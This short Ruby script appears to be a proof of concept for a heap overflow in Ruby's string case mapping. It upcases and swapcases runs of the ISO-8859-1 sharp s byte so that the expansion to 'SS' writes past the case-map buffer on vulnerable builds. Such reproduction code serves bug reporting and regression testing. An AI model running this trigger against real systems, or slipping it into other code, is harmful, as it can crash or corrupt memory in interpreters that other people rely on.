# Upcasing ISO-8859-1 sharp s (0xDF) turns 1 byte into 2 ("SS").
# Vulnerable builds write the 2nd byte past the case-map buffer when exactly one byte is left.
%w[ISO-8859-1 Windows-1252].each do |enc|
  1.upto(80) do |n|
    s = ("\xDF".b * n).force_encoding(enc)
    s.upcase
    s.swapcase
  end
end
puts "poc-done #{RUBY_VERSION}"
